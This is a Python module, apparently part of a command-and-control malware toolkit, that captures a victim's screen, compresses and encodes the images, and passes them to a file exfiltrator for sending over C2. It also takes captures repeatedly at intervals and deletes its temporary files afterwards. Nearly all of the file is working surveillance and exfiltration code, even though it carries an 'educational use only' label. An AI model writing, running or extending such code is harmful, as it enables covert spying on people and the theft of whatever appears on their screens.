"""
Screenshot capture module
Captures screen and exfiltrates via C2

EDUCATIONAL USE ONLY
"""
import io
import base64
from datetime import datetime
from pathlib import Path
import sys

_project_root = str(Path(__file__).parent.parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

try:
    from PIL import ImageGrab
    SCREENSHOT_AVAILABLE = True
except ImportError:
    SCREENSHOT_AVAILABLE = False
    print("[!] Warning: PIL/Pillow not installed")
    print("[!] Install with: pip install Pillow")


class ScreenCapture:
    """Screen capture functionality"""

    def __init__(self):
        if not SCREENSHOT_AVAILABLE:
            raise ImportError("Pillow library required for screenshots")

    def capture_screen(self, save_path: str = None) -> bytes:
        """
        Capture full screen
        Returns: Image bytes (PNG format)
        """
        try:
            # Capture screenshot
            screenshot = ImageGrab.grab()

            # Save to bytes
            img_bytes = io.BytesIO()
            screenshot.save(img_bytes, format='PNG')
            img_data = img_bytes.getvalue()

            # Optionally save to file
            if save_path:
                with open(save_path, 'wb') as f:
                    f.write(img_data)

            return img_data

        except Exception as e:
            print(f"[!] Screenshot failed: {e}")
            return None

    def capture_window(self, bbox: tuple = None) -> bytes:
        """
        Capture specific window/region
        bbox: (left, top, right, bottom)
        """
        try:
            if bbox:
                screenshot = ImageGrab.grab(bbox=bbox)
            else:
                screenshot = ImageGrab.grab()

            img_bytes = io.BytesIO()
            screenshot.save(img_bytes, format='PNG')
            return img_bytes.getvalue()

        except Exception as e:
            print(f"[!] Window capture failed: {e}")
            return None

    def capture_to_base64(self) -> str:
        """
        Capture screen and encode to Base64
        Useful for direct transmission
        """
        img_data = self.capture_screen()
        if img_data:
            return base64.b64encode(img_data).decode()
        return None

    def capture_with_quality(self, quality: int = 85) -> bytes:
        """
        Capture screen with compression
        quality: 1-100 (higher = better quality, larger size)
        """
        try:
            screenshot = ImageGrab.grab()

            # Convert to RGB if necessary
            if screenshot.mode != 'RGB':
                screenshot = screenshot.convert('RGB')

            # Save as JPEG with quality setting
            img_bytes = io.BytesIO()
            screenshot.save(img_bytes, format='JPEG', quality=quality)
            return img_bytes.getvalue()

        except Exception as e:
            print(f"[!] Compressed capture failed: {e}")
            return None

    def get_screen_info(self) -> dict:
        """Get screen resolution and info"""
        try:
            screenshot = ImageGrab.grab()
            return {
                'width': screenshot.width,
                'height': screenshot.height,
                'mode': screenshot.mode,
                'format': 'PNG'
            }
        except:
            return {}


class ScreenshotExfiltrator:
    """Integrates screenshot capture with C2 exfiltration"""

    def __init__(self, exfiltrator):
        """
        Initialize with file exfiltrator instance
        exfiltrator: Instance of FileExfiltrator
        """
        self.capture = ScreenCapture()
        self.exfiltrator = exfiltrator

    def capture_and_exfil(self, quality: int = 75) -> str:
        """
        Capture screenshot and exfiltrate
        Returns: session_id
        """
        print("[*] Capturing screenshot...")

        # Capture with compression
        img_data = self.capture.capture_with_quality(quality)

        if not img_data:
            raise Exception("Screenshot capture failed")

        # Save temporarily
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        temp_path = f"/tmp/screenshot_{timestamp}.jpg"

        with open(temp_path, 'wb') as f:
            f.write(img_data)

        print(f"[+] Screenshot saved: {len(img_data)} bytes")

        # Exfiltrate
        from common.config import DATA_TYPES
        session_id = self.exfiltrator.exfiltrate_file(
            temp_path,
            data_type=DATA_TYPES.get('SCREENSHOT', 'screenshot')
        )

        # Clean up
        try:
            import os
            os.remove(temp_path)
        except:
            pass

        return session_id

    def capture_interval(self, interval: int = 60, count: int = 5):
        """
        Capture screenshots at intervals
        interval: Seconds between captures
        count: Number of captures
        """
        import time

        sessions = []

        for i in range(count):
            print(f"[*] Capture {i+1}/{count}")

            try:
                session_id = self.capture_and_exfil()
                sessions.append(session_id)
                print(f"[+] Exfiltrated: {session_id}")

            except Exception as e:
                print(f"[!] Capture {i+1} failed: {e}")

            if i < count - 1:
                print(f"[*] Waiting {interval}s...")
                time.sleep(interval)

        return sessions


# Example usage
if __name__ == '__main__':
    if not SCREENSHOT_AVAILABLE:
        print("[!] Install Pillow: pip install Pillow")
        sys.exit(1)

    print("=== Screenshot Capture Demo ===\n")

    capture = ScreenCapture()

    # Get screen info
    info = capture.get_screen_info()
    print(f"Screen: {info['width']}x{info['height']} ({info['mode']})")

    # Capture full screen
    print("\n[*] Capturing screenshot...")
    img_data = capture.capture_screen()

    if img_data:
        print(f"[+] Captured: {len(img_data)} bytes ({len(img_data)/(1024*1024):.2f} MB)")

        # Save test screenshot
        test_path = "/tmp/test_screenshot.png"
        with open(test_path, 'wb') as f:
            f.write(img_data)
        print(f"[+] Saved to {test_path}")

    # Capture with compression
    print("\n[*] Capturing with compression (quality=50)...")
    compressed = capture.capture_with_quality(quality=50)

    if compressed:
        print(f"[+] Compressed: {len(compressed)} bytes ({len(compressed)/(1024*1024):.2f} MB)")
        compression_ratio = (1 - len(compressed)/len(img_data)) * 100
        print(f"[+] Compression: {compression_ratio:.1f}% size reduction")

    # Base64 encoding (for transmission)
    print("\n[*] Encoding to Base64...")
    b64_data = capture.capture_to_base64()
    if b64_data:
        print(f"[+] Base64 length: {len(b64_data)} chars")
        print(f"[+] Sample: {b64_data[:50]}...")
